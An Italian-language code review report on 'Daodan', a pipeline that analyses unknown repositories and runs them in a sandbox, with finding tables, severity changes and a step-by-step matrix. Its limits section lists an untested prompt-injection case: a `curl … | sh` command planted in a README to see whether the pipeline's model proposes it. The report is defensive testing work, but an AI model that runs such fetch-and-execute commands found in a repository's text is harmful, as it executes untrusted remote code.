# Deep review di Daodan: rapporto finale

**Oggetto.** Daodan, cioè la pipeline in nove passi più l'orchestrazione: comprensione statica, pre-map, comandi,
preparazione ed esecuzione in Kiri, osservazione, grafo e passo 9. Il rapporto dice se Daodan sa prendere un repository
sconosciuto, capirne la struttura e le tecnologie, sapere che cosa serve e come installarlo, prepararlo, eseguirlo e
osservarlo in Kiri con un'architettura semplice e generalizzabile. È la base dell'implementazione successiva.

**Base.**

| Revisione | Commit di Daodan | Fork `stack-analyzer-daodan` | Delta rilevante verso `199f9723` |
|---|---|---|---|
| Review 1 (codice) | `ca66dcc4` | `v1.27.6-daodan.14` | Mancano 47 commit. La riesecuzione su Modal dei 146 test di caratterizzazione dà a `199f9723` esiti identici a `ca66dcc4` test per test, quindi nessuno di quei comportamenti è cambiato. I commit successivi toccano host, ZAP, Build Units, limiti dei worker e cronologia degli esiti: `1278ec1f` limita le CPU della preparazione, `697254bf` esclude la suite diversa nello stesso slot, `4d8c3f4c` verifica la porta solo per il web, `d9891888` valida i nomi dei pacchetti, `9af76dc5` toglie il lettore PEP 440 a mano, `da459f32` aggiunge due voci a `RETRIED`, `aa3589e6` cambia l'uscita del pre-map senza toccare le etichette di cache, `15dc7a05` promuove i servizi Compose a moduli. |
| Review 2 (specifiche) | `53d7a12c` | `.15` | Il task `hosts` nel passo 4 entra fra `ca66dcc4` e `53d7a12c` (R2-2). |
| Review 3 (end-to-end) e Review 4 (avversariale, prove su Modal) | `199f9723` = `origin/develop` (riverificato) | `v1.27.6-daodan.15` (`3a950867`) | Base del rapporto. |

Il rapporto precedente (`/mnt/project-files/daodan-review/rapporto-revisione-daodan.md`, su `988a39e5`, aggiornato su
`ca66dcc4`) è valutato nella sezione B: fra `988a39e5` e `199f9723` ci sono 152 commit.

**Metodo.** Quattro revisioni indipendenti, ognuna con note per area e una sintesi che rilegge il codice per ogni P1:
1. R1 legge il codice per componenti.
2. R2 confronta specifiche, ADR e codice.
3. R3 segue il dato lungo il percorso reale, passo per passo.
4. R4 fa una revisione avversariale: cerca di confutare R1-R3, riproduce su Modal, valuta la generalizzabilità su
   progetti mai visti e la metodologia dei benchmark.

Le prove della R4 sono 15 corse Modal su una copia di `199f9723`, in tre ambienti:
- **Python puro** (`modal run tests/modal_pytest.py`), con stack-analyser e Secretlint veri dove servono: py1 (2 corse),
  py2 (3 corse), riesecuzione dei 146 test della revisione precedente (1 corsa).
- **VM Modal con il Kiri reale di Daodan** (`modal run tests/modal_engine_pytest.py --smoke …`): kiri1 (1 corsa), kiri2
  (2 corse), general (1 corsa), r23 (1 corsa).
- **Gateway LLM interno** (`modal run tests/modal_live_llm.py`): 4 tentativi, tutti fermi alla connessione (general-llm
  ×2, gateway-retry, llm-probe).

Rete: ogni analisi ha usato `egress.analysis(..., allow_all_hosts=True)`, cioè «consenti una volta» per quella sola
analisi. `egress.answered` è vuoto in tutte le analisi stampate e nessun host è stato aggiunto agli elenchi
preapprovati.

Verso dei test: nei test R4, **FAILED = difetto riprodotto** (il test afferma il comportamento corretto). Nei 146 test
di caratterizzazione rieseguiti, **PASSED = difetto ancora presente**.

**Limiti.**
- Niente è stato compilato o eseguito sulla macchina locale. Il codice dei progetti è girato solo in Kiri, nella VM
  Modal. R1-R3 sono revisioni di sola lettura e non è stato fatto alcun controllo automatico dei Markdown.
- **Gateway LLM.** `llm.janura.com:443` non ha accettato connessioni TCP da Modal in nessuno dei quattro tentativi
  (fase `connect`, 120 s, prima di TLS). È un problema di setup, non di Daodan né della chiave. Per questo il
  comportamento del modello reale non è misurato: L1 (README → APT), L2 (`curl … | sh` iniettato nel README), L3
  (pacchetto dati) e il costo in token del task `commands`. Tutte le prove sul modello usano risposte simulate.
- **Non eseguiti su Modal:**
  - corse concorrenti (R1-8, R2-9), due «Riprova» (R2-13), Electron e Tauri, Renovate reale su `uses-with` (R3-25);
  - fork reale sulle regole di cartella (R3-10), passo 9 con esclusioni Linguist (R3-11), digest del TTL (R3-14);
  - Remix Cloudflare (R3-17), corpus con `explore=True` (R3-34);
  - varianti di R3-5 (`fetch` lato server, pnpm), R3-19 (`uv run pytest`, Poetry), R3-24 (servizi) e R3-21 (TypeScript);
  - i nuovi finding R4 di sola lettura: R4-DEP-1, R4-DEP-2, R4-RUN-1..4, R4-LLMORCH-1..2.
- I benchmark non sono stati rieseguiti. I loro numeri sono ricalcolati a campione dai file committati.
- Le stime delle righe eliminabili vengono da R1 su `ca66dcc4`. Sono state ricontate a `199f9723` solo dove lo dice il
  testo.

**Legenda delle evidenze.**
- **M**: riprodotto su Modal. Comprende la riesecuzione dei 146 test di caratterizzazione, citati come «R
  `<id>`» quando passano ancora.
- **FV**: fatto verificato nel codice di `199f9723`.
- **IP**: ipotesi plausibile, non provata.
- **NV**: non verificabile con i mezzi della revisione.

Le severità sono quelle finali di R4 (§7 della sintesi), aggiornate con le ultime prove (R2-3 riprodotto su Kiri).

---

## A. Verdetto complessivo

**Maturità reale: Daodan funziona sui casi noti e non è ancora affidabile su un repository sconosciuto.** È un
prototipo avanzato con un nucleo architetturale sano, ma ha perdite di classe sistematiche e nessuna misura sul codice
corrente.

Che cosa regge (M, FV):
- **Nessun P0.** Nessun percorso esegue codice del progetto sull'host. Tutte le corse Kiri usano il motore di Daodan
  nella VM, e lo stack-analyser è uno strumento di Daodan che legge una copia.
- **Il principio regge nella forma.** «Il codice trova e riporta, il modello valida, la persona approva, Kiri esegue»:
  nessuna proposta del modello viene preselezionata, Kiri esegue tutto, e la pipeline senza modello non si rompe.
- **Lo schema del caso noto funziona davvero.** Se l'APT è letterale in un job Ubuntu di GitHub o GitLab il cui step
  dei test nomina il runner, il pacchetto viene installato e la suite passa (G1, M). Un web frontend singolo viene
  avviato ed esplorato, anche su `::1` (M). Una GUI Python arriva alla finestra (M).
- **I benchmark sono onesti nei numeri.** Ogni ricalcolo a campione coincide.

Perché non è affidabile su un repository sconosciuto:
1. **Sette cause radice P1, tutte riprodotte su Modal (F1-F7).** Il perimetro ha più definizioni. I prerequisiti di
   sistema sono sollevati fuori dal loro contesto e non verificati, fino al **falso successo silenzioso** di un pacchetto
   APT assente registrato come installato. Il lettore CI scarta in silenzio ciò che non sa valutare. L'ambiente del
   modulo non è uno solo. La prontezza confonde «il processo serve» con «l'app è sana». Gira codice che la persona non
   ha scelto. I monorepo pnpm e Yarn non hanno legami interni.
2. **Il silenzio è il guasto più frequente.** In quasi metà dei finding il sistema non fallisce in modo visibile: perde
   un dato o registra un esito sbagliato senza gap (scenari 2, 5, 7, 11-15, 19-21, 24, 27-28, 31-32, 36-39, 46, 48 e 50 di E.17; il 3 in parte). Dove la
   persona vede qualcosa, spesso la causa è travisata: «listening on …» come motivo di `not_ready`, «python: command
   not found», `chosen_command_gone` dopo una conferma, «Esito totale» per un dialogo d'errore.
3. **Lo stesso fatto ha più proprietari in sei punti.** Perimetro, superficie, ambiente Python, appartenenza al modulo,
   ingressi e freschezza: sono la causa comune di circa metà dei finding.
4. **La generalizzazione si ferma allo schema del caso noto.** Il meccanismo dei prerequisiti è generico nella forma
   (nessun `if` per Tesseract) ma fallisce dietro un wrapper (`make test`, lo stesso NormCap), da Dockerfile, README,
   script, dati, librerie ctypes e step `python …` (G2-G8, M). Il modello, l'unica via prevista per ciò che il codice
   non trova, non ha una forma valida per i dati e scarta le proposte giuste con cause false (G7, M).
5. **Nessuna proprietà centrale è misurata sul codice corrente.** Il solo benchmark end-to-end (`module-runtime`) ha
   l'ultima corsa completa 374 commit fa, non conserva file di risultati e misura la prontezza, non l'osservazione.
6. **Le criticità precedenti non sono state toccate.** Nessuna delle 160 voci del rapporto precedente è risolta e
   verificata; 9 sono risolte in parte (sezione B). I 152 commit sono andati su host, ZAP, Build Units e limiti dei
   worker, non sul percorso dei prerequisiti né sull'esecuzione.

**Dove le review precedenti avevano sbagliato** (E.15-E.16):
- Hanno sovrastimato la severità dove il guasto è visibile, opt-in o sicuro: dieci P1 scendono a P2 e cinque P2 a P3.
- Hanno sottostimato i falsi successi: R4-kiri2-1 e il `total` col backend spento salgono, R2-18 diventa P1.
- Sei affermazioni di R1-R3 sono smentite in parte, e tre confutazioni interne della R4 sono rovesciate dalle prove.

---

## B. Stato delle criticità precedenti

Fonte: il rapporto precedente (sezioni 1-4 con gli id C01-C13, sezioni 5-9), confrontato con `199f9723`. Sono unite le
note `r4-prior-1`, `r4-prior-2` e `r4-prior-rerun`, cioè la riesecuzione su Modal dei 146 test di caratterizzazione:
1 failed, 145 passed, identica a `ca66dcc4`.

Colonna «Prova»: **R** = id della riproduzione precedente che passa ancora; **M** = prova R4; **L** = solo lettura del
codice e della storia.

**Conteggi per classe (160 voci).**

| Classe | Voci | Id |
|---|---|---|
| Risolta e verificata | 0 | — |
| Risolta parzialmente | 9 | C07.6, C08.16, C10.1, C10.3, C10.4, C10.5, S6-pyseries, S8.5a, P9-24b |
| Ancora presente | 146 | tutte le altre, compresa S6-proxyopt (presente; effetto non verificabile) |
| Superata dall'evoluzione architetturale | 0 | Nessuna voce. Tutti i moduli importati dalle riproduzioni esistono ancora. La sola giustificazione superata è quella della riga `==X.Y.*` (S6-pyseries), che resta risolta in parte. |
| Regressione | 0 | Nessuna voce del rapporto precedente è peggiorata per un commit. La regressione misurata di R3-5 (sveltekit-realworld, esplorato il 12-01 su Docker e `not_ready` l'11-12 su Kiri) non era fra le criticità precedenti. |
| Non verificabile | 4 | S5.5-a, S5.5-b, S5.5-d, S5.5-e |
| (Raccomandazione rispettata, non una criticità) | 1 | P9-25 |

Quattro prove contraddicono la lettura del rapporto precedente. In ogni caso vale la prova:
1. **C08.17** era P3 nel rapporto («`-o APT::Cmd::Pattern-Only` assente»). La prova Kiri mostra un falso successo
   silenzioso: la voce sale a **P1** come R4-kiri2-1 (F2).
2. **S5.2-H1-6** diceva che un nome di un'altra release è «rumoroso, exit 71». È falso per i nomi con `.` o `+`, che
   passano in silenzio.
3. **C12.2.** Nella riesecuzione il test `R3_B_6` fallisce, ma solo su un'asserzione di controllo: la costante
   `RETRIED` è cresciuta con `da459f32`. Le asserzioni del difetto passano ancora. È un falso segnale di correzione: la
   voce è ancora presente.
4. **C09.3.** La riscrittura `install_steps` vale anche per gli step di start e del cancello (`dynamic/runner.py:253`),
   non solo per l'osservatore. G6 lo riproduce.

In più, la parte risolta di **C10.4** (un esito per ogni app in `work`) registra un esito sbagliato: `total` per un
backend fermato e per un dialogo d'errore (M, kiri1). Resta quindi «risolta parzialmente».

### B.1 Sezioni 1-4 (C01-C13)

| Id | Sev. orig. | Classe | Prova | Nota a `199f9723` |
|---|---|---|---|---|
| C01.1 | P1 | Ancora presente | R R1-A.1, R1-B.1, R1-G.1, R1-H.1, R2-A.1; M py1 | `_applies:297-299`, `_gitlab_guarded`: servizi dei job condizionali persi senza gap (F3) |
| C01.2 | P2 | Ancora presente | R R1-A.3; M kiri2 | Due forme riconosciute; `ubuntu-20.04` senza causa (F2) |
| C01.3 | P2 | Ancora presente | R R4-H1.4; M py1 | Causa solo sullo step del test |
| C01.4 | P3 | Ancora presente | L | Stesso ordine in `renovate.py:644-650` |
| C04.1 | P2 | Ancora presente | R R1-G.2 | `module_derive.package_scopes:759-776` |
| C04.2 | P2 | Ancora presente | R R1-G.3 | `app_view.py:71-81` senza `optional` |
| C11.1 | P2 | Ancora presente | R R3-E.2 | `runner.py:125,156,180`: servizi di tutti i job per ogni modulo |
| C11.2 | P2 | Ancora presente | R R1-G.8 | `enrich_with_premap:971-988` |
| C11.3 | P2 | Ancora presente | R R3-C.3 | `dynamic/__init__.py:983` |
| C04.3 | P3 | Ancora presente | L | `variables_of` per slot |
| C11.4 | P3 | Ancora presente | L | `services(record)` senza filtro |
| C08.1 | P2 | Ancora presente | R R1-B.5, R1-C.4, R1-B.8, R4-H1.2 | Grafie non sollevate, senza traccia |
| C08.2 | P2 | Ancora presente | R R1-A.5, R4-V8.N1 | `_ci_steps`, `_tests_of` invariati |
| C08.3 | P2 | Ancora presente | R R4-H1.2 | Nessun `RUNNER_OS` esportato |
| C08.4 | P2 | Ancora presente (fissata come scelta) | R R1-B.6, R1-G.4, R1-F.3, R1-C.4 | `d9891888`: `_package_name` vuole un ultimo carattere alfanumerico; `g++` scarta l'intera riga e un test lo afferma |
| C08.5 | P2 | Ancora presente | R R1-A.6 | `cd` ignorato in `_unlinked` |
| C08.6 | P2 | Ancora presente | R R1-B.3; M py1 | GitLab senza progetto misurato; `cd` non seguito |
| C08.7 | P2 | Ancora presente | R R1-A.8 | `SETUP:180` |
| C08.8 | P2 | Ancora presente | R R3-C.5 | `renovate.py:554-555` |
| C08.9 | P2 | Ancora presente | R R1-G.5 | `setup-*` come pacchetti `github-actions` |
| C08.10 | P3 | Ancora presente | L | Regex `\w+Error:` |
| C08.11 | P3 | Ancora presente | L | Solo GitHub e GitLab letti |
| C08.12 | P3 | Ancora presente | L | `shell.direct_commands` senza gap fuori grammatica |
| C08.13 | P3 | Ancora presente | L | `option`/`shlex.join` |
| C08.14 | P3 | Ancora presente | L | `INSTALLERS`, `PIP` senza nota di valutazione |
| C08.15 | P3 | Ancora presente | L | `steps_script` chiude con `exit 0` |
| C08.16 | P3 | Risolta parzialmente | L | Tolto il lettore PEP 440 (`9af76dc5`); mancano le note e le righe del registro per `workflow_linux.mjs`, `INSTALLERS` e GitLab |
| C08.17 | P3 → **P1** | Ancora presente, severità alzata | M kiri2 | Falso successo silenzioso (R4-kiri2-1, F2) |
| C03.1 | P1 | Ancora presente | R R2-C.1, R3-C.4, R4-V3.N1 | Chiave sostituita dalla fusione |
| C03.2 | P1 | Ancora presente | R R3-C.1; M py1 | Il primo comando dello strumento di build vince (F3) |
| C06.1 | P2 | Ancora presente | R R1-E.2, R4-H2.2 | `_same` senza argv per `ci` |
| C03.3 | P2 | Ancora presente | R R1-A.4, R2-A.4, R3-C.9 | Il primo job vince |
| C03.4 | P2 | Ancora presente | R R4-H1.1, R3-F.2, R1-A.7, R1-B.7 | Due regole «esegue il runner» |
| C03.5 | P2 | Ancora presente | R R3-F.2 | Benchmark solo sul ramo opzionale |
| C06.2 | P2 | Ancora presente | L | Piano senza il testo del passo |
| C06.3 | P2 | Ancora presente | R R4-H2.4; M py2 | `confirm` per slot |
| C06.4 | P2 | Ancora presente | R R2-B.11 | `confirm` sostituisce l'autore |
| C03.6 | P2 | Ancora presente | R R1-B.4 | Setup GitLab con la riga di test della prima suite |
| C06.5 | P3 | Ancora presente | L | Spec e ADR 12-05 non aggiornati |
| C02.1 | P1 | Ancora presente | R R1-E.1, R1-F.1, R1-A.2, R1-H.2, R1-B.2; M kiri2 | Un nome ferma tutto il run (F2) |
| C02.2 | P2 | Ancora presente | L | `keep_root`, preparazione come root |
| C02.3 | P2 | Ancora presente | L | Nessun documento decide il fallimento |
| C02.4 | P2 | Ancora presente | R R1-A.2, R1-H.2, R1-B.2, R1-C.2, R1-F.2; M kiri2 | Contesto del job perso; anche silenzioso (R4-kiri2-1) |
| C02.5 | P2 | Ancora presente | L | Quattro righe apt con politiche opposte |
| C02.6 | P3 | Ancora presente | L | Nessun `continue-on-error`/`allow_failure` |
| C12.1 | P2 | Ancora presente | R R3-A.1, R4-H2.7 | Identità sull'inventario, contenuto dall'albero vivo |
| C12.2 | P2 | Ancora presente | R R3-B.6 (parte del difetto), R3-E.7, R4-H2.5 | Guasti della macchina riusati dalla cache |
| C12.3 | P2 | Ancora presente | R R4-H3.2 | Host canonico chiuso senza richiesta né gap |
| C12.4 | P2 | Ancora presente | R R1-E.3 | Due calcoli dei passi che girano |
| C12.5 | P3 | Ancora presente | L | `_slot_steps:936-937` |
| C12.6 | P3 | Ancora presente | L | Cache `explore.json` solo con `choices is None` |
| C12.7 | P3 | Ancora presente | L | `_constraints` con `==` |
| C09.1 | P1 | Ancora presente | R R3-B.2, R4-V6.N1 | Il cancello eredita `python_too_old`/`python_unavailable` |
| C09.2 | P1 | Ancora presente | R R3-B.3, R3-C.2 | Ciò che uno step lascia fuori da `/work` si perde |
| C09.3 | P2 | Ancora presente, nel perimetro del rapporto | R R1-C.5; M general G6, kiri2 | Confluisce in R4-GEN-1 (P1, F4) |
| C09.4 | P2 | Ancora presente | R R2-A.8 | Step senza l'ambiente del modulo |
| C09.5 | P2 | Ancora presente | L | `uv sync` esatto su `UV_PROJECT_ENVIRONMENT` |
| C09.6 | P2 | Ancora presente | R R3-B.1; M kiri1 | Righe di verifica senza `deps` |
| C09.7 | P2 | Ancora presente | R R1-E.7, R1-H.5, R4-V6.N1 | `python_unavailable` al primo intervallo |
| C09.8 | P2 | Ancora presente | R R3-A.2 | `PYTHON`, `PIP_FILES` invariati |
| C09.9 | P2 | Ancora presente | L | `sudo` tolto solo in `requested` |
| C09.10 | P3 | Ancora presente | M general G8 | `libraries.lines` solo per il desktop |
| C09.11 | P3 | Ancora presente | L | `setdefault`: vince il primo |
| C09.12 | P3 | Ancora presente | L | Un solo implementatore di `install_steps` |
| C10.1 | P2 | Risolta parzialmente | R R3-D.3 | `697254bf` esclude la suite diversa nello stesso slot; restano lo slot senza scelta e la doppia esecuzione |
| C10.2 | P2 | Ancora presente | R R4-H3.1 | Decide solo il codice d'uscita |
| C10.3 | P2 | Risolta parzialmente | R R3-E.3 | `4d8c3f4c`: il possesso della porta è verificato solo per il web |
| C10.4 | P2 | Risolta parzialmente | R R3-E.5; M kiri1 | Un esito per ogni app in `work`, ma `total` sbagliato e non arriva al passo 8 |
| C10.5 | P2 | Risolta parzialmente | L | `1278ec1f`: CPU della preparazione limitate; la memoria non è letta |
| C10.6 | P2 | Ancora presente | M kiri1 | Driver sincrono per app (F5) |
| C10.7 | P2 | Ancora presente | L | `READY = 90` |
| C10.8 | P3 | Ancora presente | M kiri1 | CLI e worker come avvii falliti |
| C10.9 | P3 | Ancora presente | L | Pagine con errori in `observed` |
| C10.10 | P3 | Ancora presente | R R3-E.10 | Superficie ignota = `web` |
| C10.11 | P3 | Ancora presente | M kiri1 | Dialogo d'errore = `total` |
| C10.12 | P3 | Ancora presente | L | Nessun lettore di `Procfile` |
| C05.1 | P2 | Ancora presente | R R1-D.1 | `_Grounds.command`, `check` invariati |
| C05.2 | P2 | Ancora presente | R R1-D.2 | `CiStepOption` senza `by`/`run` |
| C05.3 | P2 | Ancora presente | R R1-D.3, R2-A.5, R2-B.6 | Gap `prepares` senza lettori |
| C05.4 | P2 | Ancora presente | R R1-D.4, R1-H.7, R1-C.7 | `invocation`/`key` divergenti |
| C05.5 | P2 | Ancora presente | R R1-D.7, R3-D.2 | Identità su testo libero del modello |
| C05.6 | P2 | Ancora presente | R R1-D.5, R3-D.2; M py2 | La correzione esiste solo per `hosts` (`task.private`) |
| C05.7 | P2 | Ancora presente | R R1-D.9, R2-A.12 | README e test live invariati |
| C05.8 | P2 | Ancora presente | R R3-D.1 | Argomenti CI aggiunti al runner |
| C05.9 | P2 | Ancora presente | R R4-H2.1; M r23 | «An entry that is no alternative's stays» (F6) |
| C05.10 | P3 | Ancora presente | R R3-D.5 | `_read_unit` |
| C05.11 | P3 | Ancora presente | R R4-H2.8; M py2 | `cited`/`command` |
| C05.12 | P3 | Ancora presente | R R4-V4.N1 | `key` |
| C05.13 | P3 | Ancora presente | R R1-D.8 | «computed requirements» |
| C05.14 | P3 | Ancora presente | L | `VERSION` 8 contro 7/6 nei documenti |
| C07.1 | P2 | Ancora presente | R R3-F.1 | «The library scan missed it» |
| C07.2 | P2 | Ancora presente | R R1-G.7 | `_applies` con un default per i documenti non annotati |
| C07.3 | P2 | Ancora presente | L | Nessun caso con `packages` nei test del container |
| C07.4 | P2 | Ancora presente | L | I test Kiri accettano entrambi i rami; `network_decisions` mai affermato |
| C07.5 | P2 | Ancora presente | L; FV | `modal_corpus.py:173` senza `choices`/`explore` |
| C07.6 | P3 | Risolta parzialmente | L | `d9891888` prova i nomi ostili; restano asserzioni vuote |
| C07.7 | P3 | Ancora presente | L | `ASKED`, `label` |
| C13.1 | P2 | Ancora presente | R R1-C.3 | `--no-install-recommends --no-remove` |
| C13.2 | P3 | Ancora presente | L | ADR non aggiornati |
| C13.3 | P3 | Ancora presente | L | `_gitlab_setup` |
| C13.4 | P3 | Ancora presente | L | `SYSTEM`, facet `prepares` |

### B.2 Sezioni 5-9

| Id | Voce | Classe | Prova | Nota |
|---|---|---|---|---|
| S5.2-H1-1 | Dipendenza assente da ogni manifest; `ldd` solo per il desktop | Ancora presente | M G4, G8 | Sintomo grezzo, nessun rimedio |
| S5.2-H1-6 | Nomi di un'altra release Ubuntu «rumorosi» | Ancora presente, descrizione corretta | M kiri2 | Silenziosi per i nomi con `.`/`+` |
| S5.2-H2-6 | Installazioni fuori `INSTALLERS` cadono con `box_commands_dropped` | Ancora presente | M G7 | Vale anche per i dati |
| S5.5-a | Funzioni di stato di `@actions/expressions` | Non verificabile | — | Nessuna prova nuova |
| S5.5-b | Contenuto di `buildpack-deps:noble` mai interrogato | Non verificabile | — | — |
| S5.5-d | Tempi di `go run`/`dotnet run`; GTK e Kivy sotto Xvfb | Non verificabile | — | — |
| S5.5-e | Costo in token di `commands` con il modello vero | Non verificabile | — | Gateway irraggiungibile |
| S6-LLM | Metà LLM delle installazioni | Ancora presente | L | 0 commit |
| S6-partial | Voce `partial` legata a «computed requirements» | Ancora presente | R R1-D.8 | — |
| S6-why | `why` concatenato al nome | Ancora presente | L | — |
| S6-key | Seconda forma canonica in `key` | Ancora presente | R R4-V4.N1 | — |
| S6-proposedby | `out["prepares"]` e filtro `proposed_by` | Ancora presente | L | Codice morto |
| S6-normcapdbus | Ramo e smoke NORMCAP_DBUS | Ancora presente | L | — |
| S6-gitlabprep | Prerequisiti GitLab senza misura | Ancora presente | R R1-B.3 | — |
| S6-lenlines | Ramo `if len(lines) > 1` | Ancora presente | L | — |
| S6-isinstance | `isinstance(line, str)` superfluo | Ancora presente | L | — |
| S6-imageguard | Guardia `image != preparation.IMAGE` | Ancora presente | L | — |
| S6-digest | Tre copie del digest di buildpack-deps | Ancora presente | L | — |
| S6-aptlines | Quattro righe apt a mano | Ancora presente | L | — |
| S6-proxyopt | `-o Acquire::http::Proxy` forse superfluo | Ancora presente (effetto non verificabile) | — | Prova in Kiri non fatta |
| S6-archives | Tupla `ARCHIVES` doppione | Ancora presente (sottostimata) | L | Usata anche dal percorso del browser |
| S6-operator | Controllo delle parole operatore in `option` | Ancora presente | L | — |
| S6-sudo | Taglio di `sudo` in `requested` | Ancora presente | L | — |
| S6-installers | `INSTALLERS` senza test né valutazione | Ancora presente | L | — |
| S6-root | `step.get("root")` mai passato | Ancora presente | L | — |
| S6-exists | Parametro `exists` senza chiamanti | Ancora presente | L | — |
| S6-pyseries | `==X.Y.*` invece del risolutore | Risolta parzialmente | L | Spostato su `packaging`/`poetry-core`; resta C09.7 |
| S6-stepped | Ripiego `or stepped["steps"]` | Ancora presente | L | — |
| S6-dot | Ripiego su `"."` | Ancora presente | L | — |
| S6-renovatetool | `tool == "renovate"`, `DAODAN_WORKFLOW` | Ancora presente | L | — |
| S6-conftest | Stack analyzer solo con lo smoke | Ancora presente | L | — |
| S6-devcontainers | `DEV_CONTAINERS` con una sola immagine | Ancora presente | L | — |
| S6-declarations | Parametro `declarations` senza chiamante | Ancora presente | L | — |
| S6-boxes | Compatibilità `boxes`, `DAODAN_BOX*` | Ancora presente | L | — |
| S6-docs | Frasi di ADR e README non vere | Ancora presente | L | — |
| SQ7-explore | Cache `explore.json` fuori dall'App | Ancora presente | L | Contraddizione interna del rapporto (Q7 contro §6) |
| S7.1 | Un'installazione vista e non sollevata diventa lacuna | Ancora presente | R R1-B.5 | Nessuna `cause` |
| S7.2 | Una scelta salvata senza passo offerto lo dice | Ancora presente | R R4-H2.2 | `chosen_command_gone` solo per i comandi |
| S7.3 | Ciò che lascia un passo CI raggiunge il comando | Ancora presente | R R3-B.3 | Niente `GOPATH/bin`, `CARGO_HOME/bin`, `GITHUB_ENV` |
| S7.4 | Una sola attivazione Python | Ancora presente (più ampia) | M G6, kiri2 | R4-GEN-1 (F4) |
| S7.5 | Una suite con zero test non conta come superata | Ancora presente | R R4-H3.1 | — |
| S7.6 | Pacchetti `-dev` cercati da pkg-config | Ancora presente | M kiri2 | — |
| S8.0 | Nessun test della funzione gira in automatico | Ancora presente | L | `modal.yml:118` |
| S8.1 | Helper e fixture non annotati (ramo di compatibilità) | Ancora presente | R R1-G.7 | — |
| S8.2 | Ramo APT di `run_once` senza test ermetico | Ancora presente | L | — |
| S8.3 | I casi Kiri scelgono a mano e accettano entrambi i rami | Ancora presente | L | G1 esiste solo nella copia della review |
| S8.4 | Zero test = successo; i casi Kiri saltano senza dirlo | Ancora presente | L | — |
| S8.5a | Test di `script` con righe intere | Risolta parzialmente | L | `d9891888` |
| S8.5b | `test_boxes.py:86` conta gap senza tipo | Ancora presente | L | — |
| S8.5c | Test pip→uv con record vuoto | Ancora presente | L | — |
| S8.5d | Unico test live su Tesseract | Ancora presente | L | — |
| S8.5e | `workflow_linux.mjs` senza test | Ancora presente | L | — |
| S8.6 | Nessuna corsa del corpus prima e dopo | Ancora presente | FV | — |
| S8.7 | 146 riproduzioni fuori dal repository | Ancora presente | L | Ancora fuori; rieseguite dalla R4 su Modal |
| P9-3 | Documenti di test annotati e test APT ermetico | Ancora presente | L | — |
| P9-18/19 | Regola sull'esito e corsa del corpus | Ancora presente | L | — |
| P9-24a | Riga del registro per `@actions/expressions` | Ancora presente | L | — |
| P9-24b | CPU e memoria della preparazione | Risolta parzialmente | L | `1278ec1f`; OOM della preparazione non verificato |
| P9-25 | Nessun controllo automatico sui Markdown | Raccomandazione rispettata | L | `.github/verify.json` |

---
## C. Matrice dei nove step

La colonna «Problemi» usa gli id dei finding della sezione E. La colonna «Copertura» distingue i test del repository
dalle prove R4 su Modal e dice se percorrono il percorso reale.

| Step | Responsabilità | Comportamento atteso | Comportamento reale | Problemi | Copertura delle verifiche |
|---|---|---|---|---|---|
| 0 Orchestrazione (App, MCP, CLI, hook, pass staccato) | Portare i passi 3-5 in primo piano e 6-9 nel pass; la stessa analisi su ogni superficie | Una sola analisi, un solo predicato di freschezza, un refresh incrementale affidabile | L'App fa il checkout con `core.symlinks=false`, una cartella per commit. App e MCP usano `fast_scan`, la CLI no. L'hook rilegge tutto e fallisce per sempre se l'indice non si costruisce. `ensure_edges` decide se girano 6-9. `egress.begin/end` agiscono per progetto, senza un id di analisi (FV, IP). Il task `hosts` gira anche nella scansione rapida con il solo `DAODAN_TASK` (M). Un pass in attesa di una risposta di rete attende senza limite (IP). | F1, F8, F10, F15, F16 | `test_codebase_map_pipeline_modes`; nessun test di refresh con un file >20 MB né di concorrenza. R4: py1 (indice), py2 (R2-2) |
| 1 `list_files` | Perimetro e inventario: righe, `excluded`, `unread`, `git` | Con Git decide Git; ogni potatura è nominata; l'inventario contiene ciò che i passi leggono | Cartelle tracciate `build/`, `target/`, `venv/`, `__pycache__/` potate per nome senza motivo (M). Selezione per tipo di file: fuori lockfile non npm, `.nvmrc`, `.tool-versions`, `Jenkinsfile` e dot dir (`.circleci`, `.devcontainer`). Quattro perimetri: inventario, copia dello stack, copia del container, file della preparazione. | F1, F12 | Il test `test_list_files_leaves_out...` **fissa** il difetto. R4: `test_r3_2_*` (M) |
| 2 `read_code` | Parse, store semantico, indice lessicale | Indice costruito senza i file in gap; nessuno legge senza hash | Indice lessicale e `scope_planner` confrontano la visita con lo store senza conoscere i gap: un file >20 MB rende indice e refresh impossibili per sempre (M). Ogni byte è letto 5-7 volte. | F1, F14 | Nessun test dell'indice con gap nel repository. R4: `test_r3_1_*` (M) |
| 3 `recognize_stack` | Tecnologie con sito, pacchetti dichiarati, host | Ogni evidenza del fork su un file dell'inventario o una lacuna; record riusato se identico | Regole di cartella del fork scartate (`github` SaaS e CircleCI mai riconosciuti) con un gap fuorviante. `skipDirs` spegne `IGNORED_DIVE_PATHS`. Esiti deterministici (UTF-16, NUL) rifatti in ogni processo. Linguist toglie `cache/`, `env/`, `gradle/wrapper/`. | F1, F8, F12, F17 | `real_stack` su CI GitHub e toolkit Python; `service-hosts` misura solo i siti. Nessuna prova R4 (R3-10 e R3-11 non eseguiti) |
| 4 `find_modules` | Pre-map (unità, pacchetti, toolchain, comandi), struttura, tecnologie, host, UI | Unità e legami dallo strumento del lockfile; un modulo per unità del pre-map; freschezza per input | Senza `package-lock.json` non ci sono `depends_on` né workspace: un pacchetto interno pnpm diventa libreria esterna, e i membri Yarn non sono unità e ricevono un rimedio falso (M). Le unità a soli `requirements` sono scartate. Gradle: dipendenze lette dal testo. Il TTL di 900 s rifà tutto e cambia i digest a valle. Una risposta UI malformata è applicata come fatto (M). `hosts` è nel percorso critico (M). Il configure CMake gira senza l'APT dichiarato dalla CI (M). | F2, F7, F8, F10, F12 | `test_build_units_per_ecosystem[pnpm]` usa fatti **inventati** (`MODELS["pnpm"]`). R4: `test_r3_3_*`, `test_r3_18_*`, `test_r2_*`, `test_r3_8_*` (M) |
| 5 `find_entry_points` | Rotte, pagine, avvii dichiarati, legame alla funzione | Ogni fonte con uno stato; ogni start dichiarato è un ingresso | Noir gira sempre (bene). Le fonti dei framework sono saltate senza stato se lo stack non ha l'id. Le righe del manifesto vengono solo da Cargo `bin` e `[project.scripts]`: `setup.cfg` `console_scripts` ignorato (M), Go, JVM, .NET e npm `bin` mai ingressi. La rete «residuo» non gira in produzione. | F13, F12 | Test con output registrati per framework; `entries_vs_reference.py` su dati inventati. R4: `test_r3_16_*` (M) |
